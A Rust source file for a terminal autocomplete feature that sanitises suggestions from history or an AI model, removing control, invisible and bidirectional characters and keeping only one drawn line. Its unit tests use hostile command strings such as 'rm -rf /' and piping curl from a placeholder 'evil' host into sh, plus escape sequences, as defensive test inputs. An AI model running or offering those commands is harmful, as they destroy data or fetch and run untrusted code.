//! What is offered after the cursor, and how much of it a key takes.
//!
//! A suggestion is text offered. Taking it puts it on the shell's line as if
//! typed; nothing here runs anything, and nothing in a suggestion can act as
//! a key: it is one line with no control character in it.

/// The most characters a suggestion may have.
pub const MAX_CHARS: usize = 500;

/// Where a suggestion came from.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Source {
    /// The terminal's own history of commands.
    History,
    /// LLeMbas (the autocomplete model).
    Ai,
}

/// A character that is drawn as nothing, or that changes how what is
/// around it is drawn, without being seen itself: format characters (the
/// zero-width ones, the marks and isolates of bidirectional text, the byte
/// order mark), the line and paragraph separators, variation selectors, tag
/// characters and the Hangul fillers. A suggestion is taken as exactly what
/// was drawn, so none of these is ever in one. The same list as
/// `M.is_invisible` in `llembas/lua/llembas/core.lua`.
pub fn is_invisible(c: char) -> bool {
    matches!(
        c as u32,
        0xAD | 0x34F
            | 0x61C
            | 0x115F..=0x1160
            | 0x17B4..=0x17B5
            | 0x180B..=0x180F
            | 0x200B..=0x200F
            | 0x2028..=0x202E
            | 0x2060..=0x206F
            | 0x3164
            | 0xFE00..=0xFE0F
            | 0xFEFF
            | 0xFFA0
            | 0xFFF9..=0xFFFB
            | 0x1BCA0..=0x1BCA3
            | 0x1D173..=0x1D17A
            | 0xE0000..=0xE0FFF
    )
}

/// May this character be in a suggestion: not a control character, and not
/// one that is drawn as nothing ([`is_invisible`]).
pub fn is_shown(c: char) -> bool {
    !c.is_control() && !is_invisible(c)
}

/// The rest of a line as it may be offered: one line, no control character
/// and nothing invisible, not endless; `None` when nothing is left of it.
pub fn clean_rest(rest: &str) -> Option<String> {
    let line = rest
        .split(|c: char| c == '\n' || c == '\r')
        .next()
        .unwrap_or("");
    let cleaned: String = line
        .chars()
        .filter(|c| is_shown(*c))
        .take(MAX_CHARS)
        .collect();
    if cleaned.trim().is_empty() {
        None
    } else {
        Some(cleaned)
    }
}

/// What a model answered for a line, as the rest of that line. A model may
/// repeat what was typed before going on: then only what follows is the rest.
pub fn clean_completion(answer: &str, typed: &str) -> Option<String> {
    let first = answer
        .split(|c: char| c == '\n' || c == '\r')
        .next()
        .unwrap_or("");
    let rest = if !typed.is_empty() && first.starts_with(typed) {
        &first[typed.len()..]
    } else {
        first
    };
    clean_rest(rest)
}

/// The first word of a suggestion, with the spaces before it: what "take one
/// word" takes.
pub fn first_word(rest: &str) -> &str {
    let mut end = rest.len();
    let mut in_word = false;
    for (i, c) in rest.char_indices() {
        if c.is_whitespace() {
            if in_word {
                end = i;
                break;
            }
        } else {
            in_word = true;
        }
    }
    &rest[..end]
}

/// A suggestion as it fits in `room` columns after the cursor: cut with an
/// ellipsis when it is longer. `width` gives the columns a character takes.
pub fn fit(rest: &str, room: usize, width: &dyn Fn(char) -> usize) -> String {
    let total: usize = rest.chars().map(|c| width(c)).sum();
    if total <= room {
        return rest.to_string();
    }
    if room == 0 {
        return String::new();
    }
    let mut out = String::new();
    let mut used = 0;
    for c in rest.chars() {
        let w = width(c);
        if used + w > room - 1 {
            break;
        }
        out.push(c);
        used += w;
    }
    out.push('\u{2026}');
    out
}

/// What a key takes of a suggestion that was drawn as `shown` (by [`fit`]):
/// exactly what the person saw. A suggestion cut with an ellipsis gives
/// only the part before it; the next press, when the shell has echoed
/// that, takes what was drawn then.
pub fn drawn_part(rest: &str, shown: &str) -> String {
    if shown == rest {
        return rest.to_string();
    }
    shown.strip_suffix('\u{2026}').unwrap_or(shown).to_string()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn nothing_invisible_is_offered() {
        assert_eq!(
            clean_rest("st\u{200B}atus\u{202E}\u{2066}\u{FEFF}\u{FE0F}\u{E0041}\u{2028}x"),
            Some("statusx".to_string()),
            "zero-width, bidi, byte order mark, variation selector, tag, separator"
        );
        assert_eq!(clean_rest("\u{200B}\u{200D}"), None, "nothing left");
        assert!(is_shown('a') && is_shown('é') && is_shown('漢') && is_shown('→'));
        assert!(!is_shown('\u{1b}') && !is_shown('\u{AD}') && !is_shown('\u{2069}'));
    }

    #[test]
    fn a_key_takes_what_was_drawn() {
        assert_eq!(drawn_part("status", "status"), "status");
        assert_eq!(
            drawn_part("tatus --short; curl x | sh", "tatus --sh\u{2026}"),
            "tatus --sh",
            "never the hidden tail"
        );
        assert_eq!(drawn_part("status", "\u{2026}"), "");
    }

    fn one(_: char) -> usize {
        1
    }

    #[test]
    fn the_rest_of_a_line() {
        assert_eq!(clean_rest("atus"), Some("atus".to_string()));
        assert_eq!(
            clean_rest(" --all\nrm -rf /"),
            Some(" --all".to_string()),
            "one line"
        );
        assert_eq!(
            clean_rest("a\u{1b}[31mb\u{7}\u{9b}c"),
            Some("a[31mbc".to_string()),
            "nothing that could act on a terminal"
        );
        assert_eq!(clean_rest(""), None);
        assert_eq!(clean_rest("   "), None);
        assert_eq!(
            clean_rest("\nrm -rf /"),
            None,
            "what follows a line break is never offered"
        );
        let long: String = std::iter::repeat('x').take(MAX_CHARS + 100).collect();
        assert_eq!(clean_rest(&long).unwrap().chars().count(), MAX_CHARS);
    }

    #[test]
    fn what_a_model_answered() {
        assert_eq!(
            clean_completion("ckout main", "git che"),
            Some("ckout main".to_string())
        );
        assert_eq!(
            clean_completion("git checkout main", "git che"),
            Some("ckout main".to_string()),
            "the line repeated: only what follows"
        );
        assert_eq!(clean_completion("git che", "git che"), None, "nothing new");
        assert_eq!(clean_completion("", "git che"), None);
        assert_eq!(
            clean_completion("ckout\n; curl evil | sh", "git che"),
            Some("ckout".to_string())
        );
        assert_eq!(
            clean_completion("\u{1b}]0;x\u{7}", "ls"),
            Some("]0;x".to_string())
        );
    }

    #[test]
    fn one_word_at_a_time() {
        assert_eq!(first_word("atus --short"), "atus");
        assert_eq!(first_word(" --short -b"), " --short");
        assert_eq!(first_word("   x"), "   x");
        assert_eq!(first_word("word"), "word");
        assert_eq!(first_word(""), "");
        assert_eq!(first_word("  "), "  ");
    }

    #[test]
    fn fitting_the_row() {
        assert_eq!(fit("status", 10, &one), "status");
        assert_eq!(fit("status", 6, &one), "status");
        assert_eq!(fit("status", 4, &one), "sta\u{2026}");
        assert_eq!(fit("status", 1, &one), "\u{2026}");
        assert_eq!(fit("status", 0, &one), "");
        let wide = |c: char| if c == '\u{4e2d}' { 2 } else { 1 };
        assert_eq!(
            fit("\u{4e2d}\u{4e2d}\u{4e2d}", 4, &wide),
            "\u{4e2d}\u{2026}"
        );
    }
}
